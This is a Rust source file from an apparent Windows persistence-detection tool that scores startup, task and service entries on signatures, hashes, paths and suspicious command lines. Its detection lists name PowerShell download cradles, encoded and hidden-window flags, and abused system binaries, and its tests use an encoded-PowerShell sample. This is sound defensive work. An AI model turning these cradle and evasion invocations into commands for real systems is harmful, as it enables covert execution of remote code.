use std::path::Path;

use crate::evidence::Evidence;
use crate::hash_intel::ThreatIntelProvider;
use crate::model::{AttackInfo, PersistenceEntry, PersistenceSource, RiskLevel, ScoredEntry};
use crate::signature::SignatureStatus;

const SIGNED_DISCOUNT: i32 = 40;
const INVALID_SIGNATURE_PENALTY: i32 = 40;
const UNSIGNED_WITH_WARNINGS_PENALTY: i32 = 10;

const DROP_ZONE_TOKENS: [&str; 4] = [
    "appdata/local/temp",
    "windows/temp",
    "downloads",
    "users/public",
];

/// Second-tier zones: common malware landing spots that also host legitimate
/// software (updaters in ProgramData, per-user apps in Roaming). Worth half
/// a drop zone — a floor of Suspicious on their own, never Safe-by-default
/// when combined with anything else, but not an automatic HighRisk.
const SOFT_ZONE_TOKENS: [&str; 2] = ["programdata", "roaming"];

const TRUSTED_TOKENS: [&str; 3] = ["program files", "system32", "syswow64"];

const SNEAKY_POWERSHELL_TOKENS: [&str; 3] = ["-enc", "-windowstyle hidden", "-w hidden"];

/// Script-cradle fragments. Unlike the LOLBIN gate, these fire on the
/// COMMAND CONTENT regardless of which program runs: a signed helper whose
/// autorun arguments contain `IEX (` or `DownloadString` is the classic
/// signed-malware pattern Defender never inspects. Encoded/hidden
/// PowerShell is deliberately NOT here — the sneaky-PowerShell heuristic
/// already owns `-enc`/`-w hidden` and double-counting would inflate the
/// same behavior twice.
const CRADLE_TOKENS: [&str; 8] = [
    "iex ",
    "iex(",
    "invoke-expression",
    "downloadstring",
    "downloadfile",
    "frombase64string",
    "javascript:",
    "vbscript:",
];

/// Known Windows script-host / LOLBin executables (file names, lowercase).
/// A *signed* copy of one of these with suspicious arguments is the classic
/// living-off-the-land pattern, so command-line heuristics must decide —
/// see `discounts_suppressed` in `score_with_signals`.
const LOLBIN_NAMES: &[&str] = &[
    "powershell.exe",
    "pwsh.exe",
    "cmd.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "wscript.exe",
    "cscript.exe",
    "msbuild.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "msiexec.exe",
    "installutil.exe",
];

/// True when `program` (already normalized: lowercase, `/` separators) is a
/// known LOLBin by exact file name. File-name equality — not substring — so
/// `evilpowershell.exe` does not match.
fn is_lolbin_program(program: &str) -> bool {
    let file = program.rsplit('/').next().unwrap_or(program);
    LOLBIN_NAMES.contains(&file)
}

/// True if the given file name or path matches a C.U.R.E system binary.
pub fn is_cure_binary_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let file = lower.rsplit(['/', '\\']).next().unwrap_or(&lower);
    matches!(
        file,
        "cure-watch.exe" | "cure.exe" | "cure_gui.exe" | "cure-gui.exe" | "cure-cli.exe"
    )
}

fn is_pe_file(path: &Path) -> bool {
    if let Ok(mut f) = std::fs::File::open(path) {
        use std::io::Read;
        let mut magic = [0u8; 2];
        if f.read_exact(&mut magic).is_ok() {
            return &magic == b"MZ";
        }
    }
    false
}

pub fn extract_program_path(command: &str) -> &str {
    let trimmed = command.trim();
    if let Some(unquoted) = trimmed.strip_prefix('"') {
        return match unquoted.find('"') {
            Some(end) => &unquoted[..end],
            None => unquoted,
        };
    }
    trimmed.split_whitespace().next().unwrap_or(trimmed)
}

/// Strips architecture / platform tokens from the end of an executable stem.
/// E.g. "ffmpeg-x64" -> "ffmpeg", "node_x64" -> "node", "tool-win64" -> "tool".
pub fn strip_arch_tokens(mut s: &str) -> &str {
    for _ in 0..2 {
        let lower = s.to_ascii_lowercase();
        if lower.ends_with("-x64")
            || lower.ends_with("-x86")
            || lower.ends_with("_x64")
            || lower.ends_with("_x86")
        {
            s = &s[..s.len() - 4];
        } else if lower.ends_with("win64") || lower.ends_with("win32") {
            s = &s[..s.len() - 5];
        } else if lower.ends_with("-windows") {
            s = &s[..s.len() - 8];
        } else {
            break;
        }
    }
    s
}

/// Checks if an executable stem corresponds to a standard developer or system tool.
/// Only exempts authentic version patterns (e.g. "python312", "node-v20"), never
/// arbitrary long random strings (e.g. "python_9823749823").
pub fn is_standard_developer_tool(s: &str) -> bool {
    let lower = s.to_ascii_lowercase();
    let lower = strip_arch_tokens(&lower);

    const EXACT_TOOLS: &[&str] = &[
        "python",
        "pythonw",
        "node",
        "npm",
        "npx",
        "pnpm",
        "yarn",
        "rustc",
        "cargo",
        "rustup",
        "rust-analyzer",
        "ffmpeg",
        "ffprobe",
        "ffplay",
        "git",
        "bash",
        "sh",
        "deno",
        "bun",
        "go",
        "javac",
        "java",
        "ruby",
        "perl",
    ];
    if EXACT_TOOLS.contains(&lower) {
        return true;
    }

    // Versioned python binaries: "python3", "python311", "python312", "python3.12", "pythonw3.11"
    if let Some(rest) = lower
        .strip_prefix("pythonw")
        .or_else(|| lower.strip_prefix("python"))
    {
        let rest = rest.strip_prefix('-').unwrap_or(rest);
        if !rest.is_empty()
            && rest.len() <= 6
            && rest.chars().all(|c| c.is_ascii_digit() || c == '.')
        {
            return true;
        }
    }

    // Versioned node binaries: "node-v20", "node-v18.16.0", "node-20"
    if let Some(rest) = lower.strip_prefix("node") {
        let rest = rest.strip_prefix('-').unwrap_or(rest);
        let rest = rest.strip_prefix('v').unwrap_or(rest);
        if !rest.is_empty()
            && rest.len() <= 8
            && rest.chars().all(|c| c.is_ascii_digit() || c == '.')
        {
            return true;
        }
    }

    // Versioned cargo commands: "cargo-clippy", "cargo-fmt"
    if let Some(rest) = lower.strip_prefix("cargo-") {
        if !rest.is_empty()
            && rest.len() <= 12
            && rest.chars().all(|c| c.is_ascii_alphabetic() || c == '-')
        {
            return true;
        }
    }

    false
}

pub fn looks_randomized(name: &str) -> bool {
    let stem = name.split('.').next().unwrap_or(name);
    let stripped = strip_arch_tokens(stem);
    if is_standard_developer_tool(stripped) {
        return false;
    }
    let compact: Vec<char> = stripped
        .chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .collect();
    let len = compact.len();
    if len < 6 {
        return false;
    }
    let digits = compact.iter().filter(|c| c.is_ascii_digit()).count();
    if digits * 5 > len * 2 {
        return true;
    }
    if len >= 8 {
        let vowels = compact
            .iter()
            .filter(|c| matches!(c.to_ascii_lowercase(), 'a' | 'e' | 'i' | 'o' | 'u'))
            .count();
        if vowels * 10 < len {
            return true;
        }
    }
    false
}

/// True for a bare `{XXXXXXXX-...}` class ID with nothing else — the shape
/// of a COM TreatAs target. Such strings are identifiers, not programs.
fn is_bare_guid(text: &str) -> bool {
    let t = text.trim();
    let inner = t
        .strip_prefix('{')
        .and_then(|s| s.strip_suffix('}'))
        .unwrap_or(t);
    inner.len() == 36
        && inner.chars().filter(|c| *c == '-').count() == 4
        && inner.chars().all(|c| c.is_ascii_hexdigit() || c == '-')
}

pub fn risk_level(score: i32) -> RiskLevel {
    if score >= 40 {
        RiskLevel::HighRisk
    } else if score >= 15 {
        RiskLevel::Suspicious
    } else {
        RiskLevel::Safe
    }
}

/// Live scoring path used by the CLI and GUI: performs real Authenticode
/// and known-bad-hash lookups when a resolved executable path is available.
/// Callers should resolve the path once via
/// [`crate::signature::resolve_executable_path`] and pass it in.
pub fn score_entry(entry: &PersistenceEntry, exe_path: Option<&Path>) -> ScoredEntry {
    let signature = match exe_path {
        Some(path) => crate::signature::check_signature(path),
        None => SignatureStatus::Unknown,
    };
    let hash_match = exe_path.and_then(crate::hash_intel::check_hash);
    score_with_signals(entry, signature, hash_match.as_deref())
}

/// Evidence detail text for a hash-IOC hit: verdict + feed provenance +
/// description.
///
/// The description comes from the IOC list (fixture data today); it is shown
/// — capped — so the operator can judge evidence quality instead of staring
/// at a bare "malware" chip. The `Known Malware Hash` prefix keeps the GUI's
/// red chip matcher working (see app.js `reasonChipLabel`).
pub fn hash_hit_reason(description: &str) -> String {
    const MAX_DESC_CHARS: usize = 120;
    let capped: String = description.chars().take(MAX_DESC_CHARS).collect();
    let capped = if description.chars().count() > MAX_DESC_CHARS {
        format!("{capped}…")
    } else {
        capped
    };
    format!(
        "Known Malware Hash [{}]: {capped}",
        crate::hash_intel::fixture_provider().provider_label()
    )
}

/// Pure scoring core: identical logic to [`score_entry`] but with the
/// signature verdict / hash-IOC result injected, so it is unit-testable on
/// any platform without touching the filesystem or WinTrust.
///
/// Verdict precedence (strongest first — each level overrides the ones
/// below; see tests `precedence_*`):
/// 1. known-bad hash IOC → [`RiskLevel::HighRisk`] (exact SHA-256 match
///    against the local list; feed provenance + description shown in the
///    reason so the operator can judge evidence quality).
/// 2. revoked/invalid signature → +40 (High on its own from a zero base).
/// 3. heuristics: drop zone +30, randomized name +25, sneaky PowerShell
///    +25, profile exe +10, missing service image +30.
/// 4. trusted location −20, valid signature −40 (never below zero).
/// 5. unsigned/unknown alone → no signal.
///
/// What "−20 trusted" means: the command path contains a whole
/// `Program Files` / `System32` / `SysWOW64` component, i.e. the binary
/// was installed through a trusted location rather than dropped somewhere
/// writable. It is a *location* signal, not a trust verdict on the binary
/// itself — which is why F-LOLBIN-1 suppresses it (with the Valid discount)
/// for known script-host LOLBins when a command-line heuristic fires.
///
/// Score thresholds ([`risk_level`]): <15 Safe, 15–39 Suspicious, ≥40 HighRisk.
///
/// Publisher identity NEVER affects precedence (display only): an exact hash
/// or a broken signature beats a valid signature, and signed malware exists.
pub fn score_with_signals(
    entry: &PersistenceEntry,
    signature: SignatureStatus,
    hash_match: Option<&str>,
) -> ScoredEntry {
    score_with_expander(entry, signature, hash_match, &expand_command)
}

/// Production `%VAR%` expansion used by [`score_with_signals`].
fn expand_command(command: &str) -> String {
    crate::scanners::services::expand_env_vars(command)
}

/// Same scorer with an injectable expander.
///
/// The expansion seam exists so tests can pin `%TEMP%` to a fixture value.
/// Expansion reads the *host* environment, so a test that asserted the real
/// `%TEMP%` lands in a drop zone would pass on a default Windows profile and
/// fail wherever the OS relocated TEMP (non-standard deployment roots, CI
/// sandboxes, containers). The heuristic under test is "expand before you
/// match", not "this machine's TEMP is under AppData\Local\Temp".
fn score_with_expander(
    entry: &PersistenceEntry,
    signature: SignatureStatus,
    hash_match: Option<&str>,
    expand: &dyn Fn(&str) -> String,
) -> ScoredEntry {
    let mut score: i32 = 0;
    let mut evidence: Vec<Evidence> = Vec::new();

    // F-LOLBIN-1: expand `%VAR%` across the WHOLE command line (program and
    // arguments alike) before any heuristic sees it, so `%TEMP%\payload.exe`
    // matches the drop-zone tokens. Same helper services use for ImagePath;
    // identity off Windows (tests stay platform-independent there).
    // Detection Engine v2: scheduled-task `Arguments` (and second+ actions)
    // are part of what the heuristics must judge — `powershell.exe -enc AAAA`
    // used to score 0 because arguments lived outside `entry.command`.
    let expanded_command = expand(&entry.scorer_command());
    let command_norm = normalize(&expanded_command);
    let program_norm = normalize(extract_program_path(&expanded_command));

    let drop_zone = DROP_ZONE_TOKENS
        .iter()
        .any(|t| path_has_token(&command_norm, t));
    let soft_zone = !drop_zone
        && SOFT_ZONE_TOKENS
            .iter()
            .any(|t| path_has_token(&command_norm, t));
    let trusted = TRUSTED_TOKENS
        .iter()
        .any(|t| path_has_token(&command_norm, t));
    let sneaky_powershell = command_norm.contains("powershell")
        && SNEAKY_POWERSHELL_TOKENS
            .iter()
            .any(|t| command_norm.contains(t));

    // Detection Engine v2: script cradles fire on content, not on the
    // program name. `IEX`/`DownloadString`/encoded payloads inside an
    // autorun argument are hostile regardless of how signed the host is.
    let cradle = CRADLE_TOKENS.iter().any(|t| command_norm.contains(t));

    // Self-protection: C.U.R.E's own background daemons and binaries are trusted
    // components and must never be penalized by location heuristics (like sitting
    // in Roaming/Startup) unless spoofed by an invalid signature, known-bad hash,
    // or non-PE script payload.
    let is_cure = is_cure_binary_name(&program_norm) || is_cure_binary_name(&entry.name);
    if is_cure
        && !cradle
        && !sneaky_powershell
        && hash_match.is_none()
        && signature != SignatureStatus::Invalid
    {
        let raw_path = extract_program_path(&expanded_command);
        let p = Path::new(raw_path);
        let spoofed = if p.is_file() { !is_pe_file(p) } else { false };
        if !spoofed {
            evidence.push(Evidence::observed(
                "C.U.R.E system binary (self-protection allowlist)",
            ));
            return ScoredEntry {
                entry: entry.clone(),
                score: 0,
                risk: RiskLevel::Safe,
                evidence,
                attack: AttackInfo {
                    id: String::new(),
                    name: String::new(),
                },
            };
        }
    }

    // Standard Windows desktop.ini in Startup folders
    if (entry.name.eq_ignore_ascii_case("desktop.ini") || program_norm.ends_with("/desktop.ini"))
        && !cradle
        && !sneaky_powershell
        && hash_match.is_none()
        && signature != SignatureStatus::Invalid
    {
        let raw_path = extract_program_path(&expanded_command);
        let p = Path::new(raw_path);
        let malicious = if p.is_file() {
            !crate::scanners::startup::is_standard_desktop_ini(p)
        } else {
            false
        };
        if !malicious {
            evidence.push(Evidence::observed(
                "Standard Windows desktop configuration file (desktop.ini)",
            ));
            return ScoredEntry {
                entry: entry.clone(),
                score: 0,
                risk: RiskLevel::Safe,
                evidence,
                attack: AttackInfo {
                    id: String::new(),
                    name: String::new(),
                },
            };
        }
    }

    // F-LOLBIN-1: a LOLBin pulling a remote payload (URL arg or UNC path)
    // scores at least Suspicious on its own (+25 clears the threshold even
    // with every discount withheld). LOLBin-gated: `http://` in a data
    // file path elsewhere is not this signal.
    let remote_arg = is_lolbin_program(&program_norm) && has_remote_arg(&command_norm);

    // Detection Engine v2: persistence that points at a network share from a
    // NON-LOLBIN program (a Startup entry running `\\server\share\tool.exe`).
    // The LOLBin case already scored above; this closes the plain-UNC gap at
    // Suspicious weight. URLs stay lolbin-gated (benign homepages).
    let network_share = !remote_arg && has_unc_path(&command_norm);

    // F-LOLBIN-1: a signed script host with suspicious command-line
    // arguments must not be laundered by location/signature discounts.
    // When a command-content heuristic fires (sneaky PowerShell, remote
    // arg, cradle — or a drop zone behind a LOLBin), the heuristics decide
    // alone: NEITHER the trusted (-20) NOR the Valid (-40) discount
    // applies. Penalties (Invalid +40, hash) are untouched, and with no
    // heuristic firing scoring is unchanged.
    let discounts_suppressed = cradle
        || sneaky_powershell
        || remote_arg
        || (is_lolbin_program(&program_norm) && drop_zone);
    let trusted_effective = trusted && !discounts_suppressed;
    if discounts_suppressed {
        evidence.push(Evidence::observed(
            "suspicious command content: trust discounts withheld",
        ));
    }

    if drop_zone {
        score += 30;
        evidence.push(Evidence::observed(
            "+30 command path sits in a temp/downloads/public drop zone",
        ));
    }
    if soft_zone {
        score += 15;
        evidence.push(Evidence::observed(
            "+15 command path sits in ProgramData/Roaming (common malware landing spot)",
        ));
    }
    if trusted_effective {
        score -= 20;
        evidence.push(Evidence::observed(
            "-20 command path is a trusted install location (Program Files/System32)",
        ));
    }

    if looks_randomized(&entry.name) && entry.source != PersistenceSource::ComHijack {
        // COM finding names are CLSID GUIDs by construction — every one of
        // them "looks random", so the heuristic must not fire there.
        score += 25;
        evidence.push(Evidence::observed(
            "+25 entry name looks randomly generated",
        ));
    }

    // COM TreatAs redirections point at another class GUID, not a path:
    // evidence only, never scored (a bare GUID is not a program).
    if entry.source == PersistenceSource::ComHijack && is_bare_guid(&entry.command) {
        evidence.push(Evidence::observed("COM class redirection target (TreatAs)"));
    }
    if sneaky_powershell {
        score += 25;
        evidence.push(Evidence::observed(
            "+25 PowerShell invoked with encoded command or hidden window",
        ));
    }

    if cradle {
        score += 25;
        evidence.push(Evidence::observed(
            "+25 command arguments fetch or execute remote/encoded script content",
        ));
    }

    if remote_arg {
        score += 25;
        evidence.push(Evidence::observed(
            "+25 script host invoked with remote argument (URL/UNC)",
        ));
    }

    if network_share {
        score += 15;
        evidence.push(Evidence::observed(
            "+15 autorun points at a network share (Defender skips these)",
        ));
    }

    let profile_exe =
        program_norm.ends_with(".exe") && program_norm.contains("/users/") && !trusted_effective;
    if profile_exe {
        score += 10;
        evidence.push(Evidence::observed(
            "+10 executable runs directly from a user profile folder",
        ));
    }

    // --- Detection Engine v2: binary reputation signals ---
    // Applied after heuristics so the unsigned penalty can see whether
    // other warning signs are already on the board. Evidence details double
    // as GUI chip tags — keep them short (see app.js reasonChipLabel).
    match signature {
        // F-LOLBIN-1: the Valid discount is withheld for script hosts with
        // suspicious arguments (already noted above); the binary is still
        // scored on its heuristics alone.
        SignatureStatus::ValidSigned if !discounts_suppressed => {
            evidence.push(Evidence::observed(format!(
                "-{SIGNED_DISCOUNT} Valid Signature"
            )));
            score -= SIGNED_DISCOUNT;
        }
        SignatureStatus::ValidSigned => {}
        SignatureStatus::Invalid => {
            evidence.push(Evidence::observed(format!(
                "+{INVALID_SIGNATURE_PENALTY} Invalid Signature"
            )));
            score += INVALID_SIGNATURE_PENALTY;
        }
        SignatureStatus::Unsigned if score > 0 => {
            evidence.push(Evidence::observed(format!(
                "+{UNSIGNED_WITH_WARNINGS_PENALTY} Unsigned Binary"
            )));
            score += UNSIGNED_WITH_WARNINGS_PENALTY;
        }
        SignatureStatus::ValidRevocationUnknown => {
            // Scoreless evidence: the signature verifies but revocation is
            // unverified (offline cache). Never the trusted discount, never
            // a penalty. Worded to avoid the GUI's "valid signature" chip
            // matcher (see app.js reasonChipLabel) — this must not render
            // as a trust chip.
            evidence.push(Evidence::observed(
                "signed but revocation unverified (offline)",
            ));
        }
        SignatureStatus::Unsigned | SignatureStatus::Unknown => {}
    }

    let mut scored = ScoredEntry {
        entry: entry.clone(),
        score: score.max(0),
        risk: RiskLevel::Safe,
        evidence,
        attack: attack_info_for(&entry.source),
    };
    scored.risk = risk_level(scored.score);

    if let Some(description) = hash_match {
        // Precedence 1: exact IOC match beats every heuristic, even a valid
        // signature (signed malware exists). Provenance + description shown
        // so the operator sees WHAT matched and from WHICH feed.
        scored
            .evidence
            .push(Evidence::observed(hash_hit_reason(description)));
        scored.risk = RiskLevel::HighRisk;
    }

    scored
}

/// True when a normalized command line hands a LOLBin a remote payload:
/// `http://`, `https://`, `ftp://` (matched as `://`), or a UNC path
/// (`\\host\share`, normalized to `//host/share`). Pure over the already
/// normalized string so it is unit-testable without the environment.
fn has_remote_arg(command_norm: &str) -> bool {
    if command_norm.contains("://") {
        return true;
    }
    has_unc_path(command_norm)
}

/// True when a normalized command line references a UNC network path
/// (`//host/share…`). Pure over the already-normalized string.
fn has_unc_path(command_norm: &str) -> bool {
    command_norm.split_whitespace().any(|tok| {
        let t = tok.trim_matches('"');
        t.starts_with("//") && t.len() > 2 && !t[2..].starts_with('/')
    })
}

fn normalize(text: &str) -> String {
    text.trim().to_ascii_lowercase().replace('\\', "/")
}

/// Component-wise token match on an already-`normalize`d path.
///
/// A token matches only whole `/`-separated components (multi-segment tokens
/// like `appdata/local/temp` must align to consecutive components), so
/// `…\Program Files-fake\…` or `…\mysystem32backup\…` no longer count as
/// trusted/drop-zone hits.
///
/// Known limit (documented, out of scope here): a directory genuinely NAMED
/// `system32` outside the real one (`C:\Temp\system32\evil.exe`) still
/// matches — ruling that out needs canonicalization against %SystemRoot%,
/// which is environment-dependent and does not belong in the scorer.
pub fn path_has_token(normalized_path: &str, token: &str) -> bool {
    let components: Vec<&str> = normalized_path.split('/').collect();
    let want: Vec<&str> = token.split('/').collect();
    if want.is_empty() || want.len() > components.len() {
        return false;
    }
    components
        .windows(want.len())
        .any(|window| window == want.as_slice())
}

// ---------------------------------------------------------------------------
// Service scoring (Detection Engine v2, same weights as persistence).
//
// Heuristic signals reuse the generic vocabulary so GUI chips keep working;
// service-specific evidence (start type, account, state, missing image) is
// appended AFTER scored signals so chips show verdicts first.
// Thresholds are identical: HighRisk ≥ 40, Suspicious ≥ 15.
// ---------------------------------------------------------------------------

/// True when a service image deserves the full IOC hash lookup: it resolved
/// to a real file OUTSIDE the trusted install locations. Trusted-location
/// binaries skip hashing (perf: hashing every system service binary per
/// scan is pure cost; the signature verdict still applies).
pub fn service_needs_hash(image_path: &str, exe: Option<&std::path::Path>) -> bool {
    if exe.is_none() {
        return false;
    }
    let norm = normalize(image_path);
    !TRUSTED_TOKENS.iter().any(|t| path_has_token(&norm, t))
}

pub fn score_service(
    record: &crate::scanners::services::ServiceRecord,
    image_missing: bool,
    signature: SignatureStatus,
    hash_match: Option<&str>,
) -> ScoredEntry {
    let mut score: i32 = 0;
    let mut evidence: Vec<Evidence> = Vec::new();

    let image_norm = normalize(&record.image_path);
    let drop_zone = DROP_ZONE_TOKENS
        .iter()
        .any(|t| path_has_token(&image_norm, t));
    let trusted = TRUSTED_TOKENS
        .iter()
        .any(|t| path_has_token(&image_norm, t));

    if image_missing {
        score += 30;
        evidence.push(Evidence::observed(
            "+30 service image is missing from disk (hollowed, removed, or typo-squat path)",
        ));
    }
    if drop_zone {
        score += 30;
        evidence.push(Evidence::observed(
            "+30 service image sits in a temp/downloads/public drop zone",
        ));
    }
    if trusted {
        score -= 20;
        evidence.push(Evidence::observed(
            "-20 service image is a trusted install location (Program Files/System32)",
        ));
    }

    let sneaky_powershell = image_norm.contains("powershell")
        && SNEAKY_POWERSHELL_TOKENS
            .iter()
            .any(|t| image_norm.contains(t));
    if sneaky_powershell {
        score += 25;
        evidence.push(Evidence::observed(
            "+25 service command line hides PowerShell (encoded or hidden window)",
        ));
    }

    match signature {
        SignatureStatus::ValidSigned => {
            evidence.push(Evidence::observed(format!(
                "-{SIGNED_DISCOUNT} Valid Signature"
            )));
            score -= SIGNED_DISCOUNT;
        }
        SignatureStatus::Invalid => {
            evidence.push(Evidence::observed(format!(
                "+{INVALID_SIGNATURE_PENALTY} Invalid Signature"
            )));
            score += INVALID_SIGNATURE_PENALTY;
        }
        SignatureStatus::Unsigned if score > 0 => {
            evidence.push(Evidence::observed(format!(
                "+{UNSIGNED_WITH_WARNINGS_PENALTY} Unsigned Binary"
            )));
            score += UNSIGNED_WITH_WARNINGS_PENALTY;
        }
        SignatureStatus::ValidRevocationUnknown => {
            // Scoreless evidence (see score_with_signals): not trusted,
            // not bad.
            evidence.push(Evidence::observed(
                "signed but revocation unverified (offline)",
            ));
        }
        SignatureStatus::Unsigned | SignatureStatus::Unknown => {}
    }

    // Evidence last (chips show the first rows): start type, account, state.
    evidence.push(Evidence::observed(format!(
        "service starts {}",
        record.start_type.label()
    )));
    if !record.account.is_empty() {
        evidence.push(Evidence::observed(format!("runs as {}", record.account)));
    }
    if !record.state.is_empty() {
        evidence.push(Evidence::observed(format!(
            "state at scan: {}",
            record.state
        )));
    }

    let mut scored = ScoredEntry {
        entry: record.entry.clone(),
        score: score.max(0),
        risk: RiskLevel::Safe,
        evidence,
        attack: attack_info_for(&record.entry.source),
    };
    scored.risk = risk_level(scored.score);

    if let Some(description) = hash_match {
        scored
            .evidence
            .push(Evidence::observed(hash_hit_reason(description)));
        scored.risk = RiskLevel::HighRisk;
    }
    scored
}

/// ATT&CK reference for a finding's source — the single source of truth
/// (frontend maps are fallback-only for stale payloads).
pub fn attack_info_for(source: &PersistenceSource) -> AttackInfo {
    match crate::attack::technique_for(source) {
        Some(t) => AttackInfo {
            id: t.id.to_string(),
            name: t.name.to_string(),
        },
        None => AttackInfo::none(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::PersistenceSource;
    use std::path::PathBuf;

    fn entry(name: &str, command: &str) -> PersistenceEntry {
        PersistenceEntry::new(PersistenceSource::StartupFolder, name, command, "")
    }

    // ---- heuristic behaviour, unchanged from v1 (Unknown / no hash) ----

    #[test]
    fn cure_watch_in_roaming_startup_is_safe() {
        let scored = score_with_signals(
            &entry(
                "cure-watch.exe",
                r"C:\Users\tester\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\cure-watch.exe",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert_eq!(scored.score, 0);
        assert!(scored
            .evidence
            .iter()
            .any(|e| e.detail().contains("self-protection allowlist")));
    }

    #[test]
    fn standard_desktop_ini_in_startup_is_safe() {
        let scored = score_with_signals(
            &entry(
                "desktop.ini",
                r"C:\Users\tester\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\desktop.ini",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert_eq!(scored.score, 0);
        assert!(scored
            .evidence
            .iter()
            .any(|e| e.detail().contains("desktop.ini")));
    }

    #[test]
    fn trusted_binary_is_safe() {
        let scored = score_with_signals(
            &entry("AcmeTray", r#""C:\Program Files\Acme\acmetray.exe" /quiet"#),
            SignatureStatus::Unknown,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert_eq!(scored.score, 0);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("-20")));
    }

    #[test]
    fn system32_task_is_safe() {
        let scored = score_with_signals(
            &entry(
                "DiskCleanup",
                r"C:\Windows\System32\cleanmgr.exe /autoclean",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert_eq!(scored.score, 0);
    }

    #[test]
    fn temp_folder_random_name_is_high_risk() {
        let scored = score_with_signals(
            &entry("a7x9k2p9", r"C:\Users\bob\AppData\Local\Temp\a7x9k2p9.exe"),
            SignatureStatus::Unknown,
            None,
        );
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored.score >= 40);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("+30")));
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("+25 entry name")));
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("+10")));
    }

    #[test]
    fn encoded_powershell_is_flagged() {
        let scored = score_with_signals(
            &entry(
                "OfficeTelemetry",
                "powershell.exe -nop -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("PowerShell")));
        assert_eq!(scored.score, 25);
        assert_eq!(scored.risk, RiskLevel::Suspicious);
    }

    #[test]
    fn hidden_window_powershell_is_flagged() {
        let scored = score_with_signals(
            &entry(
                "UpdaterSvc",
                "poWERSHELL -WindowStyle Hidden -File C:\\tools\\sync.ps1",
            ),
            SignatureStatus::Unknown,
            None,
        );
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().contains("PowerShell")));
        assert_eq!(scored.score, 25);
    }

    #[test]
    fn plain_user_profile_exe_gets_small_bump_only() {
        let scored = score_with_signals(
            &entry("toolkit", r"C:\Users\bob\toolkit.exe"),
            SignatureStatus::Unknown,
            None,
        );
        assert_eq!(scored.score, 10);
        assert_eq!(scored.risk, RiskLevel::Safe);
    }

    #[test]
    fn unresolved_path_preserves_v1_scoring() {
        // no resolved file => Unknown signature + no hash lookup => identical
        let e = entry(
            "OfficeTelemetry",
            "powershell.exe -nop -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA",
        );
        let live = score_entry(&e, None);
        let pure = score_with_signals(&e, SignatureStatus::Unknown, None);
        assert_eq!(live.score, pure.score);
        assert_eq!(live.risk, pure.risk);
        assert_eq!(pure.score, 25);
        assert!(!pure
            .evidence
            .iter()
            .any(|r| r.detail().contains("signature") || r.detail().contains("hash")));
    }

    // ---- Detection Engine v2: signature scoring ----

    #[test]
    fn valid_signature_scores_lower_than_unsigned_for_same_path() {
        let e = entry("a7x9k2p9", r"C:\Users\bob\AppData\Local\Temp\a7x9k2p9.exe");
        let signed = score_with_signals(&e, SignatureStatus::ValidSigned, None);
        let unsigned = score_with_signals(&e, SignatureStatus::Unsigned, None);

        assert!(signed.score < unsigned.score);
        // 65 heuristic - 40 discount = 25 => drops a level
        assert_eq!(signed.score, 25);
        assert_eq!(signed.risk, RiskLevel::Suspicious);
        assert!(signed
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("-40")));

        // unsigned +10 fires only because other warning signs exist here
        assert_eq!(unsigned.score, 75);
        assert_eq!(unsigned.risk, RiskLevel::HighRisk);
        assert!(unsigned
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("+10 Unsigned Binary")));
    }

    #[test]
    fn unsigned_binary_without_other_signals_is_not_penalized() {
        // benign-looking location: unsigned alone must not add points
        let scored = score_with_signals(
            &entry("AcmeTray", r#""C:\Program Files\Acme\acmetray.exe" /quiet"#),
            SignatureStatus::Unsigned,
            None,
        );
        assert_eq!(scored.score, 0);
        assert_eq!(scored.risk, RiskLevel::Safe);
        assert!(
            scored
                .evidence
                .iter()
                .all(|r| r.detail().starts_with("-20")),
            "only the trusted-location discount should be present"
        );
    }

    #[test]
    fn invalid_signature_forces_high_risk() {
        let scored = score_with_signals(
            &entry("toolkit", r"C:\Users\bob\toolkit.exe"),
            SignatureStatus::Invalid,
            None,
        );
        // 10 profile bump + 40 invalid signature = 50
        assert_eq!(scored.score, 50);
        assert_eq!(scored.risk, RiskLevel::HighRisk);
        assert!(scored
            .evidence
            .iter()
            .any(|r| r.detail().starts_with("+40")));
    }

    #[test]
    fn valid_signature_withheld_for_lolbin_with_heuristic() {
        // F-LOLBIN-1: sneaky powershell +25 stays Suspicious even when
        // signed — the Valid discount no longer launders script hosts with
        // suspicious arguments. (Bare `powershell.exe` program matches the
        // LOLBin list by file name.)
        let scored = score_with_signals(
            &entry(
                "OfficeTelemetry",
                "powershell.exe -nop -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA",
            ),
            SignatureStatus::ValidSigned,
            None,
        );
        assert_eq!(scored.score, 25);
        assert_eq!(scored.risk, RiskLevel::Suspicious);
        assert!(
            scored
                .evidence
                .iter()
                .all(|r| !r.detail().starts_with("-40 Valid Signature")),
            "discount must be withheld: {:?}",
            scored.evidence
        );
    }

    // ---- Detection Engine v2: hash IOC override ----

    #[test]
    fn known_bad_hash_overrides_everything_including_valid_signature() {
        let scored = score_with_signals(
            &entry(
                "DiskCleanup",
                r"C:\Windows\System32\cleanmgr.exe /autoclean",
            ),
            SignatureStatus::ValidSigned,
